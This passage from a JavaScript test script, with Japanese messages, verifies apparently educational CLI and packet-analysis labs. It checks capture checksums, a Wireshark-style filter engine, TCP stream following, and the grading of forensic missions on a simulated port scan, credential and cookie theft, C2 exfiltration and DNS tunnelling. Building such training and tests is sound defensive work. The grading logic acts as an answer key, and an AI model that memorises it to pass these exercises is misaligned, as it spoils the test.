  if (/^\/cli-lab/m.test(hdr2)) fail("_headers に /cli-lab の個別設定があります（/* の厳格 CSP を継承するはず）");
  const rootCsp = (hdr2.split(/\n(?=\S)/).find((b) => b.startsWith("/*")) ?? "").match(/Content-Security-Policy:\s*(.*)/)?.[1] ?? "";
  if (!rootCsp || /unsafe-eval/.test(rootCsp)) fail("/* の CSP が緩んでいます（/cli-lab もこの CSP で配信されます）");
  const cliOnly = (rel) => rel.startsWith("src/components/clilab/") || rel === "src/lib/cliLabEngine.ts" || rel === "src/data/cliLabFs.ts" || rel === "src/data/cliLabData.ts" || rel.startsWith("src/app/cli-lab/");
  for (const f of walkSrc(path.join(ROOT, "src")).filter((f) => /\.(ts|tsx)$/.test(f))) {
    const rel = path.relative(ROOT, f).replace(/\\/g, "/");
    const s = fs.readFileSync(f, "utf8");
    if (!cliOnly(rel) && /cliLabEngine|data\/cliLabFs|data\/cliLabData/.test(s)) fail("CLI エンジン / 仮想 FS / ミッションデータが、/cli-lab 以外から読み込まれています: " + rel);
    if (!rel.startsWith("src/components/clilab/") && /<Link[^>]*href=["']\/cli-lab/.test(s) && !/prefetch=\{false\}/.test(s)) fail("/cli-lab への Link に prefetch={false} がありません: " + rel);
  }
  if (!/<Link href="\/" prefetch=\{false\} data-cli-lab-back/.test(fs.readFileSync(path.join(ROOT, "src", "components", "clilab", "CliLabView.tsx"), "utf8"))) fail("/cli-lab から / への戻りリンクに prefetch={false} がありません");
  console.log(`  仮想 FS（access.log ${logLines} 行）・ls/cd/find/grep/awk/sort/uniq/base64/jq/ss/netstat のパイプ連携・Tab 補完を確認`);
  console.log("  M1〜M5 の証跡を、実際のコマンド出力から導出（M1 はスキャナのデコイ込み・M5 は ss と .bash_history の閲覧が前提）・誤答の拒否を確認");
  console.log("  eval/new Function なし・未対応構文と実行系コマンドはブロック・FS 不変・/cli-lab は厳格 CSP のまま（_headers に個別設定なし）");
}


// ---- パケット解析ラボ（/pcap-lab）: キャプチャの実バイト整合・フィルタエンジン・Follow TCP Stream・全ミッションの証跡・CSP 非緩和 ----
console.log("\nパケット解析ラボ（/pcap-lab）:");
{
  const PD = await import(SRC + "data/pcapLabData.ts");
  const PE = await import(SRC + "lib/pcapFilterEngine.ts");
  const A = PD.PCAP_ANSWERS;
  const P = PD.buildCapture();
  const walkSrc = (d) => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walkSrc(path.join(d, e.name)) : [path.join(d, e.name)]));
  const nos = (f) => {
    const r = PE.applyFilter(P, f);
    if (!r.ok) {
      fail(`PCAP: フィルタがエラー: ${f} → ${r.error}`);
      return [];
    }
    return r.rows.map((p) => p.no);
  };
  const rowsOf = (f) => nos(f).map((n) => P[n - 1]);
  const eq = (name, got, want) => {
    if (JSON.stringify(got) !== JSON.stringify(want)) fail(`PCAP: ${name}: 期待 ${JSON.stringify(want)} / 実際 ${JSON.stringify(got)}`);
  };

  // 0) キャプチャ：件数・決定性・実バイト列の整合（長さ・IPv4 / TCP / ICMP チェックサム）
  if (P.length < 40 || P.length > 60) fail(`パケット数が 40〜60 の範囲外: ${P.length}`);
  if (JSON.stringify(PD.buildCapture()) !== JSON.stringify(P)) fail("キャプチャの生成が決定的ではありません");
  const by = (h) => h.match(/../g).map((x) => parseInt(x, 16));
  const cs = (b) => {
    let s = 0;
    for (let i = 0; i < b.length; i += 2) s += (b[i] << 8) + (b[i + 1] ?? 0);
    while (s >>> 16) s = (s & 0xffff) + (s >>> 16);
    return s;
  };
  const protos = new Set();
  P.forEach((p, i) => {
    protos.add(p.protocol);
    const b = by(p.rawHex);
    if (p.no !== i + 1) fail(`PCAP: 番号が連番ではありません: ${p.no}`);
    if (i > 0 && p.time < P[i - 1].time) fail(`PCAP: 時刻が昇順ではありません: ${p.no}`);
    if (b.length !== p.length) fail(`PCAP: Length と実バイト長が不一致: ${p.no}`);
    for (const k of ["no", "time", "srcIp", "srcPort", "dstIp", "dstPort", "protocol", "length", "info", "streamId", "layers", "payloadText", "rawHex"]) if (!(k in p)) fail(`PCAP: フィールド ${k} がありません: ${p.no}`);
    if (b[12] !== 8 || b[13] !== 0 || b[14] !== 0x45) fail(`PCAP: Ethernet/IPv4 ヘッダが不正: ${p.no}`);
    if (cs(b.slice(14, 34)) !== 0xffff) fail(`PCAP: IPv4 チェックサム不一致: ${p.no}`);
    if (((b[16] << 8) | b[17]) !== b.length - 14) fail(`PCAP: IPv4 Total Length 不一致: ${p.no}`);
    const ipStr = (o) => b.slice(o, o + 4).join(".");
    if (ipStr(26) !== p.srcIp || ipStr(30) !== p.dstIp) fail(`PCAP: IP アドレスとバイト列が不一致: ${p.no}`);
    if (b[23] === 6) {
      const seg = b.slice(34);
      if (cs([...b.slice(26, 34), 0, 6, seg.length >> 8, seg.length & 255, ...seg]) !== 0xffff) fail(`PCAP: TCP チェックサム不一致: ${p.no}`);
      if (((seg[0] << 8) | seg[1]) !== p.srcPort || ((seg[2] << 8) | seg[3]) !== p.dstPort) fail(`PCAP: TCP ポートとバイト列が不一致: ${p.no}`);
      if (typeof p.streamId !== "number") fail(`PCAP: TCP に streamId がありません: ${p.no}`);
    } else if (b[23] === 1) {
      if (cs(b.slice(34)) !== 0xffff) fail(`PCAP: ICMP チェックサム不一致: ${p.no}`);
    }
    const last = p.layers[p.layers.length - 1];
    if (last.range[1] !== b.length) fail(`PCAP: レイヤーのバイト範囲が末尾まで届きません: ${p.no}`);
    if (p.payloadText && !String.fromCharCode(...b).includes(p.payloadText)) fail(`PCAP: payloadText が生バイトに含まれません: ${p.no}`);
  });
  for (const pr of ["TCP", "HTTP", "DNS", "TLS", "ICMP"]) if (!protos.has(pr)) fail("PCAP: プロトコルが含まれていません: " + pr);

  // 1) フィルタエンジン
  const all = P.length;
  eq("空フィルタ", nos("").length, all);
  eq("http", rowsOf("http").every((p) => p.protocol === "HTTP") && nos("http").length > 0, true);
  eq("dns", rowsOf("dns").every((p) => p.protocol === "DNS") && nos("dns").length > 0, true);
  eq("tls", rowsOf("tls").every((p) => p.protocol === "TLS") && nos("tls").length === 3, true);
  eq("icmp", nos("icmp").length, 2);
  eq("tcp ⊇ http", nos("http").every((n) => nos("tcp").includes(n)), true);
  eq("ip.src ==", rowsOf("ip.src == 10.20.4.15").every((p) => p.srcIp === "10.20.4.15"), true);
  eq("ip.dst ==", rowsOf("ip.dst == 10.20.4.20").every((p) => p.dstIp === "10.20.4.20"), true);
  eq("ip.addr == は双方向", nos("ip.addr == 10.20.4.15").length, nos("ip.src == 10.20.4.15 || ip.dst == 10.20.4.15").length);
  eq("ip.addr != は「どちらも違う」", nos("ip.addr != 10.20.4.15").length, all - nos("ip.addr == 10.20.4.15").length);
  eq("CIDR", nos("ip.src == 10.20.0.0/16 && ip.dst == 10.20.0.0/16").every((n) => P[n - 1].srcIp.startsWith("10.20.") && P[n - 1].dstIp.startsWith("10.20.")), true);
  eq("tcp.port ==（双方向）", rowsOf("tcp.port == 4444").every((p) => p.srcPort === 4444 || p.dstPort === 4444) && nos("tcp.port == 4444").length === 11, true);
  eq('http.request.method == "POST"', nos('http.request.method == "POST"').length, 1);
  eq("値の引用符なし（bareword）", nos("http.request.method == POST"), nos('http.request.method == "POST"'));
  eq("dns.qry.name contains", nos('dns.qry.name contains "cdn-telemetry"').length, 8);
  // DNS の名前は長さ付きラベル（\x03www\x06google…）なので生バイトでは連続しない。Wireshark と同じく TLS の SNI だけが一致する
  eq("frame contains（生バイト）", nos('frame contains "www.google.com"'), nos('tls.handshake.extensions_server_name == "www.google.com"'));
  eq("frame contains（DNS は dns.qry.name で）", nos('dns.qry.name == "www.google.com"').length, 2);
  eq("&& / and", nos("dns && dns.flags.response == 0"), nos("dns and dns.flags.response eq 0"));
  eq("|| / or", nos("icmp || tls"), nos("icmp or tls"));
  eq("! / not", nos("!tcp"), nos("not tcp"));
  eq("! で補集合", nos("!tcp").length + nos("tcp").length, all);
  eq("括弧と優先順位", nos("icmp || tls && ip.src == 10.20.4.15").length, 2 + 2);
  eq("数値比較・16 進", nos("tcp.flags == 0x002"), nos("tcp.flags.syn == 1 && tcp.flags.ack == 0"));
  eq("> 比較", rowsOf("frame.len > 150").every((p) => p.length > 150), true);
  for (const bad of ["ip.src = 1.2.3.4", "foo.bar", "tcp.port == abc", "(http", "http ==", "ip.addr == 999.1.1.1", "ip.addr contains 10", "http && && dns", 'dns.qry.name contains "x', "tcp & udp", "http.request.method matches POST", "tcp tcp"]) {
    const r = PE.compileFilter(bad);
    if (r.ok) fail("PCAP: 不正なフィルタがエラーになりません: " + bad);
  }
  const engineSrc = fs.readFileSync(path.join(ROOT, "src", "lib", "pcapFilterEngine.ts"), "utf8").replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  if (/\beval\s*\(|new\s+Function\s*\(|\bFunction\s*\(|import\s*\(/.test(engineSrc)) fail("pcapFilterEngine.ts に eval / new Function / 動的 import が含まれています");

  // 2) ミッションの証跡がキャプチャから導出できる
  const synOnly = rowsOf("tcp.flags.syn == 1 && tcp.flags.ack == 0");
  const portsBySrc = {};
  for (const p of synOnly) (portsBySrc[p.srcIp] ??= new Set()).add(p.dstPort);
  const scanner = Object.entries(portsBySrc).sort((a, b) => b[1].size - a[1].size)[0];
  eq("M1: SYN の宛先ポート数が最多の送信元", scanner[0], A.scannerIp);
  if (scanner[1].size < 8 || Object.keys(portsBySrc).length < 2) fail("M1: スキャンのデコイ（社内の通常 SYN）がありません");
  if (!PE.judgePcap("m1", A.scannerIp).ok || PE.judgePcap("m1", "10.20.4.15").ok || PE.judgePcap("m1", "198.51.100.66").ok) fail("M1: 判定が不正");
  const post = rowsOf('http.request.method == "POST"')[0];
  const auth = String(post.fields["http.authorization"][0]);
  const cred = atob(auth.replace(/^Basic /, ""));
  eq("M2: Basic 認証のデコード", cred, `${A.adminUser}:${A.adminPass}`);
  if (!JSON.stringify(post.layers).includes(`Credentials: ${cred}`)) fail("M2: 詳細ツリーに Credentials 行がありません");
  eq("M2: Set-Cookie", rowsOf("http.set_cookie").map((p) => String(p.fields["http.set_cookie"][0]).split(";")[0]), [`ADMINSESSID=${A.session}`]);
  eq("M2: 盗んだ Cookie を外部から使用", rowsOf(`http.cookie contains "${A.session}" && ip.src == ${A.scannerIp}`).length, 1);
  for (const ok of [A.adminPass, cred, auth.replace(/^Basic /, ""), auth, A.session]) if (!PE.judgePcap("m2", ok).ok) fail("M2: 正解が通りません: " + ok);
  for (const ng of ["admin", "Summer2026", "GET /api/health"]) if (PE.judgePcap("m2", ng).ok) fail("M2: 誤答が通っています: " + ng);
  const sid = PE.c2StreamId(P);
  if (nos('frame contains "ORION-7"').length !== 0 || nos(`frame contains "${A.stolenFile}"`).length !== 0) fail("M3: 答えが 1 パケットに収まっています（分割されていない）");
  const fr = PE.followTcpStream(P, sid);
  eq("M3: Follow の向き（端末 → C2）", [fr.client, fr.server], [`${A.victimIp}:49822`, A.c2]);
  const cli = fr.segs.filter((s) => s.dir === "client").map((s) => s.text).join("");
  const srv = fr.segs.filter((s) => s.dir === "server").map((s) => s.text).join("");
  if (!cli.includes(`codename: ${A.codename}`)) fail("M3: Follow の結合結果（端末側）にコードネームがありません");
  if (!srv.includes(A.stolenFile)) fail("M3: Follow の結合結果（C2 側）にファイル名がありません");
  if (!fr.segs.some((s) => s.frames.length > 1)) fail("M3: 連続セグメントの結合が行われていません");
  eq("M3: Follow のバイト数", fr.clientBytes + fr.serverBytes, rowsOf(`tcp.stream == ${sid}`).reduce((s, p) => s + Number(p.fields["tcp.len"][0]), 0));
  eq("Follow（HTTP ストリーム）", PE.followTcpStream(P, rowsOf('http.request.method == "POST"')[0].streamId).segs.map((s) => s.dir).join(","), "client,server,client,server");
  if (PE.followTcpStream(P, 9999) !== null) fail("Follow: 存在しないストリームで null を返しません");
  for (const ok of [A.codename, A.codename.toLowerCase(), A.stolenFile, "~/finance/" + A.stolenFile]) if (!PE.judgePcap("m3", ok).ok) fail("M3: 正解が通りません: " + ok);
  for (const ng of ["ORI", "orion_pay", "ws-0415"]) if (PE.judgePcap("m3", ng).ok) fail("M3: 誤答が通っています: " + ng);
  const q = rowsOf('dns.qry.name contains "cdn-telemetry" && dns.flags.response == 0').map((p) => String(p.fields["dns.qry.name"][0]));
  const joined = q.sort().map((n) => n.split(".")[1]).join("");
  const dec = PE.decodeHex(joined);
  eq("M4: DNS ラベルの Hex を連結してデコード", dec.ok && dec.text, A.secret);
  if (q.length !== 4) fail("M4: トンネルのクエリが 4 件ではありません");
  for (const ok of [A.secretCode, A.secretCode.toLowerCase(), A.secret]) if (!PE.judgePcap("m4", ok).ok) fail("M4: 正解が通りません: " + ok);
  for (const ng of [A.tunnelDomain, joined, "ZEBRA"]) if (PE.judgePcap("m4", ng).ok) fail("M4: 誤答が通っています: " + ng);
  eq("デコーダ（Base64）", PE.decodeBase64(auth).ok && PE.decodeBase64(auth).text, cred);
  if (PE.decodeHex("zz").ok || PE.decodeHex("abc").ok || PE.decodeBase64("!!").ok) fail("デコーダが不正な入力を受け付けています");
  const none = { followed: new Set(), usedDns: false };
  if (PE.judgePcapM5(none, P, A.c2, A.firstAction).ok) fail("M5: 調査なしで通っています");
  if (PE.judgePcapM5({ followed: new Set([sid]), usedDns: false }, P, A.c2, A.firstAction).ok) fail("M5: dns フィルタ未使用で通っています");
  if (PE.judgePcapM5({ followed: new Set([0]), usedDns: true }, P, A.c2, A.firstAction).ok) fail("M5: C2 以外の Follow で通っています");
  const done = { followed: new Set([sid]), usedDns: true };
  if (!PE.judgePcapM5(done, P, A.c2, A.firstAction).ok) fail("M5: 調査後の正解が通りません");
  for (const t of PD.PCAP_M5_TARGETS) for (const a of PD.PCAP_M5_ACTIONS) if ((t !== A.c2 || a.id !== A.firstAction) && PE.judgePcapM5(done, P, t, a.id).ok) fail(`M5: 誤答が通っています: ${t}/${a.id}`);
  if (!rowsOf(`ip.addr == ${A.c2Ip} && tcp.port == ${A.c2Port}`).length) fail("M5: C2 の IP:ポートがキャプチャから導出できません");
  for (const m of PD.PCAP_MISSIONS) {
    if (m.hints.length !== 3 || !m.explain.attack || !m.explain.cause || !m.explain.defense) fail("PCAP: ヒント 3 段階・解説 3 行が揃っていません: " + m.id);
    for (const c of m.chips) if (!PE.compileFilter(c.filter).ok) fail("PCAP: ミッションのフィルタチップが不正: " + c.filter);
  }
  for (const c of PD.PCAP_COMMON_CHIPS) if (!PE.compileFilter(c.filter).ok) fail("PCAP: 早見チップが不正: " + c.filter);
  for (const p of P) for (const l of p.layers) {
    const walk = (ns) => ns.forEach((nd) => {
      if (nd.filter && !PE.compileFilter(nd.filter).ok) fail(`PCAP: 詳細ツリーの「フィルタとして適用」が不正: ${nd.filter}`);
      if (nd.filter && !PE.applyFilter(P, nd.filter).rows.some((x) => x.no === p.no)) fail(`PCAP: 詳細ツリーのフィルタが、元のパケットに一致しません: #${p.no} ${nd.filter}`);
      if (nd.children) walk(nd.children);
    });
    walk(l.nodes);
  }

  // 3) CSP を緩めていない・重いコードを / へ混入させない
  const hdr3 = fs.readFileSync(path.join(ROOT, "public", "_headers"), "utf8");
  if (/^\/pcap-lab/m.test(hdr3)) fail("_headers に /pcap-lab の個別設定があります（/* の厳格 CSP を継承するはず）");
  const rootCsp3 = (hdr3.split(/\n(?=\S)/).find((b) => b.startsWith("/*")) ?? "").match(/Content-Security-Policy:\s*(.*)/)?.[1] ?? "";
  if (!rootCsp3 || /unsafe-eval/.test(rootCsp3)) fail("/* の CSP が緩んでいます（/pcap-lab もこの CSP で配信されます）");
  const pcapOnly = (rel) => rel.startsWith("src/components/pcaplab/") || rel === "src/lib/pcapFilterEngine.ts" || rel === "src/data/pcapLabData.ts" || rel.startsWith("src/app/pcap-lab/");
  for (const f of walkSrc(path.join(ROOT, "src")).filter((f) => /\.(ts|tsx)$/.test(f))) {
    const rel = path.relative(ROOT, f).replace(/\\/g, "/");
    const s = fs.readFileSync(f, "utf8");
    if (!pcapOnly(rel) && /pcapFilterEngine|data\/pcapLabData|components\/pcaplab/.test(s)) fail("パケットデータ / フィルタエンジン / 画面が、/pcap-lab 以外から読み込まれています: " + rel);
    if (/FLAG\{/.test(s) && pcapOnly(rel)) fail("PCAP ラボのデータに FLAG{ 形式の文字列があります: " + rel);
  }
  if (!/<Link href="\/" prefetch=\{false\} data-pcap-lab-back/.test(fs.readFileSync(path.join(ROOT, "src", "components", "pcaplab", "PcapLabView.tsx"), "utf8"))) fail("/pcap-lab から / への戻りリンクに prefetch={false} がありません");
  if (!/<a href="\/pcap-lab"/.test(fs.readFileSync(path.join(ROOT, "src", "components", "sandbox", "PcapLabCard.tsx"), "utf8"))) fail("/pcap-lab への導線が通常の <a> ではありません");
  console.log(`  キャプチャ ${P.length} パケット（${[...protos].join("/")}）・全フレームの長さ／IPv4・TCP・ICMP チェックサム／ポート・IP とバイト列の一致を確認`);
  console.log("  フィルタ（プロトコル・== != > ・contains・CIDR・&& || ! と and/or/not・括弧）と構文エラー 12 種・Follow TCP Stream の結合と向き・Hex/Base64 デコーダを確認");
  console.log("  M1〜M5 の証跡をキャプチャから導出（M3 は 1 パケットでは読めない分割・M5 は Follow と dns フィルタが前提）・誤答の拒否・ツリーの ⊕ フィルタが元パケットに一致");
  console.log("  eval/new Function なし・/pcap-lab は厳格 CSP のまま（_headers に個別設定なし）・/ から非参照");
}

console.log(failures ? `\nFAILED (${failures})` : "\nALL OK");
process.exit(failures ? 1 : 0);
